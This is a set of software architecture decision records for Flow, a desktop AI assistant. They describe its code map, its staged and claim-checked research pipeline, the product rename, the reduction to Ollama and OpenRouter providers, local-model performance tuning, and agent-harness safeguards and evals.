- **Decision:** The renderer follows ADR-004:
  - Sigma 3 on graphology in a lazy chunk; Sigma itself is imported only when WebGL exists.
  - Layouts run in a worker: ForceAtlas2, dagre hierarchy and a radial ego view.
  - Semantic zoom goes areas → files → symbols, with a breadcrumb.
  - Nodes are coloured by community, folder or language from theme tokens, and sized by links,
    importance or LOC.
  - Interaction: hover and selection light a node's neighbours; impact, path and import-cycle overlays;
    the files the agent touches are highlighted live.
  - Navigation aids: a minimap, a legend, and "Show in graph" from the file tree and editor.
  - Export: PNG, SVG, JSON and GraphML.
  - The node list beside the canvas is the keyboard and screen-reader interface, and the whole map
    without WebGL.
- **Measured (spike, this repository, 434 files / 131k LOC):**
  - Building: cold build 13.9 s (parsing 3.96 s, 5.5k symbols, 19.5k references); warm rebuild 0.57 s;
    one-file incremental update 90 ms.
  - Queries: search 9 ms, impact 17 ms, insights 180 ms, file view 185 ms, GraphML export 0.7 s.
  - Rendering frame rate at thousands of nodes is measured in Phase 8.
- **Consequences:**
  - Resolution is by name, not by type, so a dynamic call or a name defined in two imported
    modules can link to the wrong or to no target. The graph is an approximation the agent is told
    to confirm with `grep` or `read_file`.
  - Languages outside the eight grammars are not indexed.
  - The optional model-written architecture summary (spec 6.6) is not built; the overview is computed
    locally.

## ADR-030 — Research: an orchestrated, verified pipeline

- **Status:** Implemented for Phase 7 (2026-10-10). The live eval (7.1/7.10) runs in Phase 9 with an
  OpenRouter key the owner enters in Settings.
- **Context:** Research was one agent loop with research tools. Three defects followed from that:
  - a run with no stored evidence could still finish as a cited success (B-031);
  - reports were stamped `citations_validated` without checking any claim (B-026);
  - follow-up questions could not build on earlier evidence.
- **Decision:** `backend/app/research/pipeline.py` drives each research turn through these stages:
  - **Route:** decide between research, answering from existing evidence, plain chat, or clarifying.
  - **Clarify:** at most three questions; a reply or "skip" continues.
  - **Plan:** a brief and sub-questions, shown and editable. Standard and Deep wait for approval
    (it can be switched off in settings); Quick never waits.
  - **Workers:** one per sub-question, three in parallel, on a configurable cheaper model, each
    with read-only tools only (`web_search`, `search_papers`, `search_wikipedia`, `fetch_page`,
    `save_note`).
  - **Reflect:** find gaps, contradictions and weak sources, and add sub-questions until the
    evidence is saturated or a budget runs out.
  - **Synthesize:** write the report from evidence notes only, with numbered sources.
  - **Verify:** see the next decision.
  - **Deliver:** code adds the verification note under "Limitations and confidence" and appends the
    source list.
- **Decision:** verification checks every cited unit (table row, list item, sentence) against the
  excerpts of the notes from the sources it cites:
  - a lexical check settles clear cases, and every number in the claim must appear in an excerpt;
  - a judge model, which sees only the claim and the excerpts, settles the rest;
  - an unsupported claim loses its citation and is marked *(unverified)*;
  - `citations_validated` is true only when this check ran.
  A run with no evidence delivers a labelled model-knowledge answer, never a cited report (B-031).
- **Decision:** approving the plan, starting a Quick run or resuming is consent for that run's
  workers to use `external_apis` tools without a prompt per call. A `deny` policy still denies.
- **Decision:** budgets come from Quick/Standard/Deep presets, and per-run limits can only lower them:
  - a run stops launching work when its sources, time or cost budget is spent;
  - the source cap never interrupts a worker mid-read; `fetch_page` refuses new sources past it;
  - the estimate before a run uses the model prices from the usage ledger.
- **Decision:** a message sent while a run is going steers it (`research_control` / steer).
- **Decision:** run state is stored per stage in `research_runs` (schema 13), and an interrupted run
  resumes from its stage with its evidence carried forward. Follow-up turns reuse the
  conversation's earlier verified notes.
- **Decision:** sources and fetching:
  - **Search providers:** Exa and Brave join Tavily as keyed providers, pinned to their official
    HTTPS hosts.
  - **Key-free sources:** arXiv, OpenAlex (no contact address is sent), Semantic Scholar and
    Wikipedia. Paper abstracts register as citeable sources.
  - **Polite fetching:** fetches use one honest user agent, honour robots.txt, are paced per host
    (arXiv 3 s, Semantic Scholar about 1/s) and are cached for 24 h in app data.
  - **Extraction:** trafilatura extracts the main content and keeps headings (B-032).
  - **Ranking and dedupe:** results are ranked by relevance, authority and recency, with dates shown.
    Sources are deduplicated by normalized URL and by content hash.
- **Decision:** the "Limited sources" label shows in the run and in the report when no search
  provider is configured or the configured one failed. The basis is restored on reopen (B-044).
- **Decision:** reports export to Markdown, HTML, PDF and DOCX from one block parser, so tables
  survive in every format (B-025). The library also ingests DOCX files and web pages by URL.
- **Consequences:**
  - Research costs more model calls than the single loop did; the presets and budgets bound it.
  - The judge is a model, so verification is strong evidence, not proof. The lexical floor and the
    per-number check catch the commonest failure: a changed figure.
  - Exa, Brave and Tavily are verified only against recorded responses ("not run live").

## ADR-031 — Product name: Flow (formerly open Friday)

- **Status:** Implemented (2026-10-10), at the owner's request.
- **Context:** The owner renamed the product from "open Friday" to **Flow**, with a new icon.
  Existing installs hold conversations, provider keys, settings, indexed documents, exported
  conversations and `.env` files made under the old name, and none of them may be lost.
- **Decision:**
  - **Renamed everywhere it is a name:**
    - UI copy, window and page titles, prompts, docs;
    - the installer and executables (`Flow Setup <version>.exe`, `Flow.exe`, Linux `flow`), the
      appId (`com.gowtham.flow`) and the frozen server (`flow-server`);
    - package names (`flow`, `flow-frontend`, `flow-e2e`, `flow-backend`) and the logger names;
    - the environment variables (`FLOW_*`), the desktop handshake (`FLOW_READY`), the WebSocket
      subprotocols (`flow.v2`, `flow.auth.*`), the preload bridge (`window.flowDesktop`), the
      design tokens (`--flow-*`) and the renderer storage keys (`flow:*`).
  - **New mark:** three waves on an indigo tile (`desktop/scripts/generate-icons.py`), with the
    same geometry in `FlowLogo.tsx` and as the page favicon.
  - **Kept, because they are storage identities:**
    - the data folder `%APPDATA%\code-chat`, the credential service `CODE_CHAT`, `code_chat.db`
      and `settings.db`, and the `.code-chat-recovery-` prefix;
    - the vector collection `open_friday_memory` and its point-id namespace, so indexed
      documents stay findable.
  - **Old spellings still accepted:**
    - `OPEN_FRIDAY_*` environment variables, when the `FLOW_*` one is unset;
    - the theme family `"friday"`, read as `"flow"`;
    - `open-friday/1` conversation exports;
    - `friday:*` renderer preferences, copied to `flow:*` once, with the originals kept for
      rollback (`migrateLegacyStorage.ts`).
- **Consequences:** An existing install upgrades in place with its data, keys and preferences
  (`backend/tests/test_rename_compat.py`). A Windows install made under the old appId is a
  separate entry in Apps & features; the data folder is shared, so uninstalling the old entry
  leaves conversations intact. Historical records (audit defect B-001) keep quoting the old name.

## ADR-032 — Code map: what connects, and why (extends ADR-029)

- **Status:** Implemented (2026-10-17), at the owner's request for a map that makes a codebase "completely
  understandable".
- **Context:** The map showed that two files were linked, but not by what. Imports recorded only the
  module, calls resolved by bare name (`services.search()` linked to any `search`, B-088), TypeScript path
  aliases became packages, and every request copied the graph and recomputed its analyses (B-087). The
  map lived in a narrow side tab.
- **Decision:** each reference records its **names** (original and local alias; `""` for a module,
  `"*"` for a wildcard, `"default"` for a JS default), its **receiver** (`a.b` in `a.b.c()`) and up to 20
  **lines**. `INDEX_VERSION` 3 makes cached indexes re-parse once.
- **Decision:** names resolve through each file's own import table first, following re-exports up to
  three hops, with tsconfig/jsconfig `paths` and `baseUrl` (JSONC, one relative `extends`), `go.mod`
  module prefixes and ES-module `.js` → `.ts` specifiers. The bare-name fallback is per language: never
  across files for Python, JS/TS and Rust; within the package (folder) for Go and Java; global for C/C++.
  It never crosses languages, and never links production code into tests.
- **Decision:** one frozen snapshot (`nx.freeze`) per graph version; PageRank, communities and the
  file graph are memoised per snapshot.
- **Decision:** new queries: a folders level; connection details for any link (kinds, names, call pairs,
  and up to 30 code lines read through the workspace jail, links refused); file outlines and metrics;
  hotspots (churn × size); the dependents of a set of files, for the changes overlay.
- **Decision:** the map opens over the whole window in place (same component, so the camera and
  selection survive) as a dialog with a focus trap; links are clickable; edge kinds have a legend with
  toggles.
- **Consequences:** resolution is still by name and import, not by type: a dynamic call or a
  re-assigned name can link to the wrong target or to none, and the agent is still told to confirm with
  `grep` or `read_file`. Measured on this repository: the first view 0.44 s, then 0.013 s.
- **Amended (2026-10-25), at the owner's request to keep only what helps a developer understand the
  code:** the map keeps the levels, search, node and connection details, Impact, this conversation's
  changes, Ask in chat, filters for tests and external packages, and one Overview (where to start
  reading, main areas, most-used files, dependencies, import cycles). It drops export and its endpoint,
  the layout, colour, size and hops choices (layout follows the level, colour is by area then by top
  folder, size is by links), the minimap, edge-kind toggles, path finding between two nodes and its
  endpoint (the agent's `graph_query` keeps it), the churn metric, and the hotspots and "unreferenced"
  lists. A fit is now set rather than animated with a zero duration, which in Sigma divided 0 by 0 and
  left the camera NaN after a search jump.

## ADR-033 — A repository map in the coding agent's instructions

- **Status:** Implemented (2026-10-17). Its default was reversed by ADR-054: the map is now off unless asked for.
- **Context:** A coding agent spends its first tool calls finding its way around (listing folders,
  grepping for entry points). The code graph already knows the layout.
- **Decision:** when the graph is ready at the first turn (waiting at most 2.5 s), the agent's system
  prompt gains a repository map in the style of Aider's: the most-connected files by PageRank with their
  main exported symbols and short signatures, within 6,000 characters (about 1,500 tokens). It is added
  once per conversation through `extend_system_prompt`, so the prefix stays stable and prompt caching
  keeps working.
- **Decision:** on by default; Settings › Code graph switches it off and states its cost per request.
- **Consequences:** every request of a coding conversation carries the map. A graph that is still
  building when the conversation starts means that conversation goes without; `graph_query` still
  answers.

## ADR-034 — Research: the user's rules and the user's sources (extends ADR-030)

- **Status:** Implemented (2026-10-18), from the features the owner chose after a survey of current
  research tools: source controls, files as sources, report styles and follow-ups.
- **Decision:** a run's **source rules** (only these sites, prefer, never use, a recency window) are a
  `SourcePolicy` stored with the run, so a resumed run keeps them.
  - Each search engine gets them as its own filters, checked against its API documentation: Tavily
    `time_range` and domain lists, Exa domains and `startPublishedDate`, Brave `freshness`, SearXNG
    `time_range`, DuckDuckGo `df` and `-site:`, `site:` scoping where an engine has no domain
    parameter, and the date filters of OpenAlex, arXiv and Semantic Scholar.
  - Every result, page (again after a redirect) and paper is checked against the rules regardless, so an
    engine that ignores a filter cannot let a source through.
  - A site name that does not parse is refused by the protocol, never dropped: an "only" list that lost
    its entries would let the run read the whole web.
  - The rules are given to the planner and the workers, and recorded under "Limitations and
    confidence".
- **Decision:** **the user's own sources** are their explicit choice and are exempt from the rules.
  - Text and PDF attachments are registered as sources of the run (`attachment:<id>`), quoted like any
    page, and listed as "your file" without an address. Images and PDFs without text are reported, not
    skipped silently.
  - Links in the question, and pages added in the plan review, are fetched before the workers start,
    through the worker tools, so the address checks, robots.txt, pacing and the user's permissions apply
    as for any fetch.
  - Workers get `read_source`, which reads on from an offset, or finds the best-matching passages, in any
    source this run has read, without network access.
- **Decision:** report **styles** (detailed, brief, comparison, literature review, fact-check) change the
  planning hint, the outline and the length cap; every style keeps the enforced Limitations section and
  the claim check.
- **Decision:** **follow-ups** are taken from the report's next-steps section, or the last reflection's
  gaps, without another model call; at most three.
- **Decision:** the report's sources export as BibTeX and RIS, with authors, venue and dates from the
  stored sources where the run kept them.
- **Consequences:** Tavily, Exa and Brave filters are verified against mocked transports and their
  documentation, not live. Only pages with a known date can be held to a recency window; undated pages
  are read.

## ADR-035 — Two model providers: Ollama and OpenRouter

- **Status:** Implemented (2026-10-20), at the owner's request: "give two options only, Ollama and
  OpenRouter".
- **Decision:** Flow runs a model in exactly two ways: on this computer with **Ollama**, or in the cloud
  through **OpenRouter** with one API key. vLLM (managed and external), the native Anthropic adapter and
  generic OpenAI-compatible endpoints are removed from the adapters, the registry, the settings API, the
  headless configuration (`LLM_PROVIDER` is `ollama` or `openrouter`, and a retired name is refused) and
  the UI.
  - Settings migration v12 archives and disables every profile of another kind instead of deleting it,
    so a conversation that used one still opens and asks to be rebound; it drops the vLLM runtime column
    and clears a selected, compaction or research-worker choice that pointed at an archived profile.
  - The retired kinds stay readable values of `ProviderKind` for those rows and for old conversation
    snapshots; nothing can create, build or run one.
  - Once per start, the API keys of archived profiles of a retired kind are deleted from the OS
    credential store, where nothing could use them.
- **Consequences:** OpenRouter still reaches Anthropic, OpenAI and many other models, through one key and
  one adapter (`OpenRouterClient`, on the OpenAI-protocol base class). A local server other than Ollama is
  no longer supported.

## ADR-036 — Local inference: load once, keep it loaded, read as little as possible

- **Status:** Implemented (2026-10-20). Measured on the owner's machine: Core Ultra 7 155H, Intel Arc
  iGPU, 15.5 GB RAM, Ollama 0.34.4, `qwen3.5:2b` (Q8).
- **Context:** on a CPU, the wait for a local answer is reading, not writing: loading the weights, then
  evaluating the prompt (about 80 tokens/s here; a coding prompt is about 3,200 tokens). Measured
  before this change, a first answer began after 49.5 s and a follow-up after 30.5 s. Four causes:
  - the connection test asked for the model's 262k maximum context while chat asked for 32k, so each
    switch reloaded the model;
  - no request sent `keep_alive`, so Ollama unloaded the model five minutes after its last use;
  - the recollections and the plan were system messages, which Ollama folds into the top of the prompt,
    so any change re-read the whole conversation;
  - the auto-title request, and research workers three at a time, pushed the conversation out of
    Ollama's single prompt cache.
- **Decision:** `app/llm/ollama_runtime.py` owns the model's place in memory.
  - It starts `ollama serve` when nothing answers at a loopback base URL (argv only, output to
    `logs/ollama-serve.log`, never a pipe), and stops a server it started when Flow exits.
  - **Amended in the final review (2026-10-22):** the server gets the same credential-scrubbed
    environment as every other subprocess, so the launch token and provider keys never reach it
    (B-102); a server Flow started that is still coming up is waited for, never started twice
    (B-103); an IPv6 host is bracketed in `OLLAMA_HOST` (B-104); and stopping it is bounded like the
    unload, so exit fits in the desktop's 15 s wait on every platform (B-105).
  - It loads the model once however many callers ask, at startup for the selected model and before each
    turn, and reports each step: a `model_status` event in the conversation, and
    `GET /providers/{id}/runtime` with `load`, `unload` and `logs`.
  - Every request carries `keep_alive`. The default, "until Flow closes", is -1 while Flow runs and an
    unload at exit; an Unload is remembered until a message or Load.
- **Decision:** **one set of options** (`client_options`) for the conversation, its compaction model,
  research workers and the connection test, so nothing loads the model a second time.
- **Decision:** **the prompt cache is kept.** Recollections and the plan travel in a `<context>` block
  on the newest user message, and an earlier message keeps the block it was sent with, so the prompt up to
  the new message is a prefix the cache holds. An opened chat or coding conversation is read into the
  cache ahead of the next message (`OllamaClient.prefill`, the turn's own payload, one token). A local
  model writes no conversation title, and research workers on one take turns.
- **Decision:** **thinking is off by default** for local models, where it is most of the wait; the
  composer's Think toggle turns it on per conversation (`ConversationSettings.thinking`), and a setting
  turns it on everywhere. A stream may stay silent for ten minutes while a long prompt is read; the old
  90 s read timeout failed such a turn and retried it from scratch.
- **Decision:** an Ollama that Flow starts gets `OLLAMA_IGPU_ENABLE=1`
  (`LocalModelSettings.use_integrated_gpu`, on by default). Ollama leaves integrated GPUs off; on the
  Arc it read prompts at 300 tokens/s against the CPU's 80, and wrote at 19 against 21. Fewer CPU
  threads were slower, so there is no thread setting.
  - **Amended in the last verification (2026-10-24):** Ollama gives a model to the GPU reporting the
    most free memory, and an integrated GPU reports the RAM it shares, so beside a discrete GPU the
    flag could put the model on the slower device (Ollama issue #16667 measured about 9× slower than
    CUDA). Ollama logs each device it found (`msg="inference compute" … type=iGPU|discrete`) before
    it answers, so when that list holds both, Flow stops the server and starts it again without the
    flag, as Ollama runs by default (B-112). That costs one extra start, at launch, only on such a
    computer; an iGPU-only or a discrete-only one starts once. Every caller waits for a start under
    way, so no turn loads the model on the server being replaced. Measured again with Ollama 0.40.6,
    neither flash attention (already on, "auto") nor a q8_0 KV cache read or wrote faster here, so
    neither is set.
- **Amended (2026-10-25), measured with `scripts/bench-local-inference.py`** (Flow's own runtime on
  port 11436, a temporary data dir, `qwen3.5:2b`, each mode's real prompt and tools):
  - **The load evaluates one token.** The first request a loaded model serves also pays the GPU's
    one-time setup: on the Arc a 210-token first chat prompt took 7.9 s to read where a second one
    took 0.8 s. Flow preloaded the model but never ran it, so the user's first message paid that. The
    load now sends a one-character prompt with `num_predict: 1`: the first chat reply went from
    10.0 s to 3.1 s (prompt reading 7.9 s to 0.9 s).
  - **Think no longer reconnects** (B-121), and a conversation created a moment ago skips the
    artifacts request before its socket opens.
  - **The cold prefix is the remaining cost.** A new coding conversation reads about 3,060 prompt
    tokens (instructions and tools): 8.6 s on the Arc and 40 s on the CPU when cold, 2.2 s and 14 s
    when the prefix is in Ollama's cache, which any earlier conversation of the same mode leaves
    there. A separate warm-up for a conversation not yet created was **not** adopted: it would have
    to reproduce the connection's assembly (approval mode, library, search, memory, graph and
    instructions), and a copy that drifts warms the wrong prefix. Creating the conversation as the
    user types was rejected too: an abandoned draft would leave an empty conversation behind.
  - **On a CPU-only computer,** 16k context instead of 32k changed nothing measurable (76 prompt
    tokens/s and about 20 output tokens/s either way) and saved 230 MB, so no device-aware context
    default was adopted. Output speed was the same on the Arc and the CPU (about 20 tokens/s); the
    GPU's gain is in reading prompts (360 against 76 tokens/s cold).
- **Consequences:** measured after, with a temporary data dir: a prepared conversation's first answer
  began in 7.7 s and a follow-up's in 1.8 s, with 3,171 of 3,234 prompt tokens from the cache. On the CPU
  through the separately run Ollama app, a cold first answer still took 48.5 s (it cannot be cached) and a
  follow-up 1.4 s. The model stays in memory while Flow runs, which is the point and the cost: 2.7 GB
  here. A hybrid model's cache is restored from checkpoints, so a read-ahead covered 84% of the first
  prompt rather than all of it. `FLOW_MANAGE_LOCAL_MODELS=0` keeps tests away from a real Ollama.

## ADR-037 — Perplexica removed

- **Status:** Implemented (2026-10-20), at the owner's request: "remove Perplexica completely".
- **Decision:** research searches with Tavily, Exa, Brave, SearXNG or DuckDuckGo. Perplexica and what
  existed only for it are removed: its adapter and profile kind, its model overrides, corpora and
  answering instructions, and the answer-engine path (`SearchResponse.answer`, `AnswerSearchProvider`,
  the "Synthesized answer" section of `web_search` and its `sources` argument, and the prompt rule for a
  synthesized answer).
  - Settings migration v13 deletes Perplexica search profiles, which hold no keys, drops the columns only
    they used, and clears a research choice that pointed at one; a stored "perplexica" backend reads as
    disabled.
- **Consequences:** a source is registered only when `fetch_page` reads it, so every citation rests on a
  page Flow read itself.

## ADR-038 — Research with a small local model and the built-in search

- **Status:** Implemented (2026-10-20), from a live run of research on `qwen3.5:2b` through Flow's own
  Ollama with the built-in DuckDuckGo search (extends ADR-030 and ADR-036).
- **Context:** the live run completed every stage, and still delivered model knowledge:
  - the workers searched and read the right pages (Wikipedia, legislation.gov.au, the 1908 Act) and ended
    without one `save_note`, so the report had no evidence;
  - one page kept from automated readers by its robots.txt announced "web verification became
    unavailable" for the whole run;
  - DuckDuckGo blocked the burst of queries three parallel workers sent, and every later query in the
    run failed at once;
  - the workers that ADR-036 makes take turns on a local model did not: each run's options reset them to
    three.
- **Decision:** **what a worker read is evidence even when it quotes nothing.** When a worker ends with
  no notes, the passages of the pages it read that best answer its sub-question are kept as notes:
  whole sentences, at most 400 characters, two per page and four per worker, sliced from the fetched
  text and saved through the same persistence as `save_note`. The report and its claim check therefore
  rest only on text the run fetched; a worker that read nothing still leaves no evidence (B-031).
- **Decision:** only a failed **search** means web verification is unavailable; a page Flow may not read
  is that source's outcome.
- **Decision:** DuckDuckGo queries go through the research host pacer (two seconds apart), and a
  rate-limited query waits three, then eight seconds and asks again before it fails. A query still
  blocked after that leaves DuckDuckGo alone for a minute: queries in the meantime fail at once, and
  every failure tells the model not to repeat the search but to use `search_wikipedia`,
  `search_papers` or a page it knows (the 2B model retried the identical query until its turns ran
  out).
- **Decision:** the number of workers at once is carried from the pipeline into each run's options.
- **Decision:** a search a worker already ran is answered with a pointer to its results and to
  `fetch_page`, not run again; a search that failed may be asked again. The guard lasts one turn
  (a worker's run is one turn): in a conversation, an edit, a regenerate or a compaction can take
  earlier results out of view (B-107, 2026-10-22). Kept quotes respect the four-per-worker cap
  within a page as well as between pages (B-108).
- **Result:** run live again after these changes, a Quick question ("When did Canberra become the capital
  of Australia, and why was it chosen?") was answered from the National Museum of Australia and
  Wikipedia: one worker read both pages and saved nothing, its four kept quotes became the evidence, and
  the claim check supported 7 of 7 cited claims, with the right dates (named 12 March 1913, Parliament
  from 9 May 1927) where model knowledge had said 26 January 1927.
- **Consequences:** a small model's report is built from verbatim passages rather than its own notes, so
  it reads more like quotations; the claim check still marks anything the passages do not support. A
  rate-limited search can add up to eleven seconds to a worker's step instead of failing it. After a
  burst, DuckDuckGo can block a computer for longer than a run: the second live run met it blocked
  from its first query, and only a configured Tavily, Exa, Brave or SearXNG profile avoids that.

## ADR-039 — The agent harness recovers the way Claude Code's does

- **Status:** Implemented (2026-10-25), at the owner's request for a coding and research harness "very
  robust like Claude Code".
- **Context:** the loop trusted the model to read before it wrote, to call each tool once, to finish
  within the output limit, to say something, and to wrap its arguments correctly. A small local model
  does none of these reliably, and an exception in one research worker took down the whole run
  (B-122 – B-127).
- **Decision:** **read before write.** `ToolContext.file_reads` keeps, per conversation, the hash the
  agent last saw of each file: `read_file` records it, a write or edit updates it. `write_file` will not
  overwrite an existing file the agent has not read or that changed since (a matching
  `expected_sha256` also counts as having seen it), and `edit_file` will not edit from a stale view. A
  new file needs no read, and an edit to a file never read is left to the exact-match rule, which
  already guards it.
- **Decision:** **no third identical call.** The same tool with the same arguments (key order and
  spacing ignored) a third time in a turn, with no successful write, edit, command or test in between,
  is answered with "its result is above" instead of being run.
- **Decision:** **finish what was cut off.** `StopReason` gains `max_tokens`, from Ollama's
  `done_reason: length` and OpenRouter's `finish_reason: length`; the answer is continued up to twice
  into the same message. The request for the rest travels with that request only.
- **Decision:** **never end on a blank.** A reply with no text and no tool call is asked for once more,
  then ends the turn with `empty_response` and a reason.
- **Decision:** **forgive the wrapping, not the content.** A ```json fence, a trailing comma and a
  double-encoded object are undone before the schema check, which stays strict; a misspelled tool name
  gets the closest real one.
- **Decision:** **a worker fails alone.** A research worker's exception is logged and reported on its
  sub-question; cancellation (`_Stopped`) still ends the run.
- **Consequences:** the model may need one more `read_file` before overwriting a file, which is the
  point. Parallel tool calls were not adopted: the registry serializes dispatch by design (per-call
  context), and local reads take milliseconds. (ADR-042 later runs read-only calls side by side,
  each on its own copy of the context.)
- **Superseded in part by ADR-040:** research has no workers any more; "a worker fails alone"
  became "a stage fails alone" (each stage has a fallback).

## ADR-040 — Research is a staged engine: Standard within 60 s, Deep within 180 s

- **Status:** Implemented (2026-10-30), from the owner's review "Changes in the flow application".
  Supersedes the worker loop of ADR-030, plan review and clarifying questions (ADR-030, ADR-034),
  the site-rules and budget UI (ADR-034) and ADR-038's worker rules. The user's own files and links
  (ADR-034) stay.
- **Context:** one agentic worker per sub-question picked each search and fetch turn by turn, with
  no stage deadlines and lexical ranking only. A run took 4–25 minutes and could not meet a one- or
  three-minute target. The owner asked for exactly two modes on a fixed timeline, no arXiv key, and
  the answer in the chat or as a report by the chosen format.
- **Decision:** **a run clock and a fallback per stage.** `RunClock` starts at the question; every
  stage ends by its second (`STANDARD_ENDS`, `DEEP_ENDS`) inside `run_stage`, which returns the
  stage's deterministic fallback when the time is up or the stage fails, so a slow model or search
  makes the answer thinner, never missing. Hard stop at 57 s and 172 s. Stop cancels every lane.
- **Decision:** **no model call has tools.** The router (≤120 tokens of JSON, heuristic fallback),
  planner, evidence picker, triage, reflection, outline, writer, summary and judge are plain calls;
  searching and reading are code. The worker model routes, extracts and writes Standard; the
  conversation's model plans and reviews Deep. Local models get one slot and batched prompts.
- **Decision:** **Tavily used as the owner specified:** `search_depth` fast for breadth and
  advanced for the hardest sub-questions, `chunks_per_source` 3, `topic`, `time_range`; `/extract`
  with the question as `query` and `failed_results` handled; 401, 429, 432 and 433 explained, and a
  run continues on the built-in search when credits run out. Credits are capped per run (Standard 4,
  Deep 25); an API model's spend per run is capped in Settings (default US$0.50). Other providers
  search only; their pages are read through `fetch_page` (SSRF guards, robots, pacing, PDFs).
- **Decision:** **the gate ranks without a model:** canonical URL, dedupe, tiers (T1 primary or
  official, T2 reference or established news, T3 other), the route's freshness, two per domain, then
  FastEmbed's `ms-marco-MiniLM-L-6-v2` cross-encoder (downloaded once, warmed in the background,
  lexical until ready) at 0.7 relevance + 0.2 tier + 0.1 recency.
- **Decision:** **evidence is numbered sentences.** The model names sentence numbers, so every
  quote is the source's own words; a deterministic floor exists before it answers. Long sources keep
  the sentences that best fit the question. The writer cites `[E#]`, mapped live to `[n]`; a check
  confirms tags, numbers and dates, and Deep adds entailment on risky sentences.
- **Decision:** **Deep:** plan (3–5 sub-questions), wave one with key-free papers (OpenAlex, then
  arXiv), triage, extract lanes and a primary-source chase, BM25 + rerank per sub-question, an interim
  brief built by code, reflect, wave two only for gaps, outline and parallel sections, summary,
  methodology appendix.
- **Decision:** **a library of what was read before:** migration 15 adds an FTS5 index over stored
  research pages, looked up beside the route inside its freshness window.
- **Decision:** **a "deny" for network tools holds for the engine's own calls**, which do not go
  through the tool registry.
- **Decision:** **one run record per delivered run** (time against the mode's, stages whose time ran
  out, searches, extracts, credits) kept in `research_runs` and shown in Settings → Usage; never sent
  anywhere.
- **Deviations from the plan:** the per-sub-question index is BM25 plus the cross-encoder, without
  dense vectors (embedding every chunk did not fit D4's 20 s on a local CPU); chat's web-search
  result list is read from the tool's text rather than a new `items` field on the event.
- **Consequences:** answers are bounded in time and cost and always cited or labelled as model
  knowledge. Research can no longer pause for a plan, and site rules are no longer offered per run
  (the tools' source policy remains for chat and coding).
- **Superseded in part by ADR-058 (2026-11-09):** the stage timings. Depth is set by the work, and
  each stage ends when its work is done; 240 s (Standard) and 600 s (Deep) are ceilings, not targets.

## ADR-041 — Projects belong to every mode

- **Status:** Implemented (2026-10-30), from the owner's review.
- **Context:** projects lived on the Chat home, created chat conversations only, and their
  conversations also filled Recents.
- **Decision:** projects move to the sidebar of all three modes, with one search over projects and
  conversations. Migration 14 adds `projects.origin_mode`; each row ends with the mode it was created
  in. A conversation in a project shows only there (`GET /sessions?in_project=false` for Recents), and
  any conversation can be moved into or out of one. The project view lists its conversations of
  every mode and starts a new one in the current mode.
- **Consequences:** the Chat home loses its Projects section; existing projects read as created in
  Chat.

## ADR-042 — A reply's activity is one block; chat's web search stops at 45 s

- **Status:** Implemented (2026-10-30), from the owner's review.
- **Decision:** thinking and read-only tool calls between two answers render as one collapsible block,
  derived from the timeline (so reopened conversations group the same way): live it says what it is
  doing, done it says what it did ("Thought for 6 s · 2 searches · 4 pages"). Edits, commands and
  approvals keep their own cards. Mod+Shift+E toggles every block.
- **Decision:** a chat turn's web use has a 45-second, four-page budget (`WebBudget`); when it is
  spent the model is asked to answer with no tools. Chat search uses Tavily `fast` with three chunks
  per result, pages have an 8 s timeout, and video and social hosts are skipped. Read-only calls from
  one model message run side by side, each on its own copy of the tool context, when none needs
  approval.
- **Decision:** the "Earlier messages summarized" panel is gone; compaction itself stays.

## ADR-043 — The coding agent runs outside the socket, and is measured

- **Status:** Phase 0 of the coding agent plan (2026-11-01), from the owner's design "CODE_CHAT Harness
  Engine". The owner chose to keep Python over the design's Rust layout: the wait on this hardware is the
  model, and the loop, tools, sandbox, checkpoints and code graph already exist and are tested.
- **Context:** nothing recorded whether the agent can finish a real task on a local model. Verification,
  checkpoints and the repository map lived in the WebSocket connection, so nothing but the app could run
  the real agent, and anything measuring it would have measured something else.
- **Decision:** `agent/coding_run.py` holds a turn and its verification rounds; the connection delegates to
  it. `agent/flags.py` turns each safeguard off for the evals, and `BARE_LOOP` is the design's baseline. The
  app leaves them all on.
- **Decision:** `backend/evals/coding/` holds small repositories judged by hidden tests. A test proves every
  task passes with its reference solution and fails untouched, so a broken task fails the build instead of
  skewing a result. Runs use `CodingRun` on 127.0.0.1:11436 with temporary data, refuse 11434, and append
  each result at once, so an interrupted evaluation resumes.
- **Consequences:** every later change to a prompt, tool description or safeguard can be compared with these
  numbers. A full run takes hours on this laptop, so prompts and tools get a smaller set per change.

## ADR-044 — The code map, reviewed on a real repository (extends ADR-032)

- **Status:** Implemented (2026-11-01), at the owner's request to improve its UI/UX and "add useful additional
  features only". What the owner removed in ADR-032 stays removed.
- **Context:** the map had only been looked at on a 3-file fixture. On this repository (660 files, 20,910
  links) selecting a file blanked the map (B-146), the top level was 103 dots (B-147), the largest folders
  were specks (B-148) and the Files level was a hairball.
- **Decision:** **areas describe the code.** Files cluster without their tests; each test then joins the area
  it uses most, so a test that imports from all over no longer merges unrelated code or names the area. With
  more than eight groups, those under three files fold into "Smaller groups", at most 24 stand alone, and no
  two share a name. The Tests filter applies at this level too. This repository went from 103 areas to 23,
  and to 13 with tests hidden.
- **Decision:** **tests start hidden**, one click away with the choice remembered per workspace. A map of a
  codebase's structure is about its code, and the Tests link on each file still says what covers it.
  `evals/`, `e2e/`, `*_tests/` and fixtures now count as tests.
- **Decision:** **every level can be read.** Areas and folders are sized by the files they hold and always
  labelled; a label that would overlap another moves the node; edges fade at rest as they multiply and draw
  strongly only for what is in focus; lists say which folder a file is in.
- **Decision:** **added, because each answers a question developers ask:**
  - "What breaks if I change this, and which tests do I run?": Impact was one status line and is now a panel
    of tests and of dependents by folder, each clickable, with Ask in chat.
  - "What do my uncommitted changes touch?": Changes now includes what `git status` lists, not only this
    conversation's edits.
  - Getting back: Back and Forward through what was opened, Alt+Left and Alt+Right.
  - Small: copy a path, Ask in chat on an area, the level and filters remembered per workspace.
- **Consequences:** a file's links are still found from imports and names, so the panel says a dynamic call can
  be missed. Rejected: a treemap for folders, and restoring path finding or the removed switchers.

## ADR-045 — Commands run in Git Bash on Windows, and the agent is told where it is

- **Status:** Implemented (2026-11-01), Phase 1 of the coding agent plan, reordered from the first evaluation runs.
- **Context:** the first runs on a real model showed edits and tool calls were mostly fine and the wasted steps
  were shell commands. The model assumes Linux (`cd /workspace && pytest`, `head -20`, `/tmp/...`), commands ran in
  Windows PowerShell 5.1, where `&&` is not valid syntax, and the prompt never said which shell it was.
  `ts-fix-slugify` spent 11 of its 17 steps this way and stopped when every call in a row failed.
- **Decision:** on Windows, commands run in Git Bash when Git for Windows is installed, and in PowerShell when it is
  not. It is found beside `git` and in the usual install folders, never as `bash` on PATH: System32's `bash.exe`
  starts WSL, a different machine. The workbench terminal stays PowerShell, since that is the person's own shell.
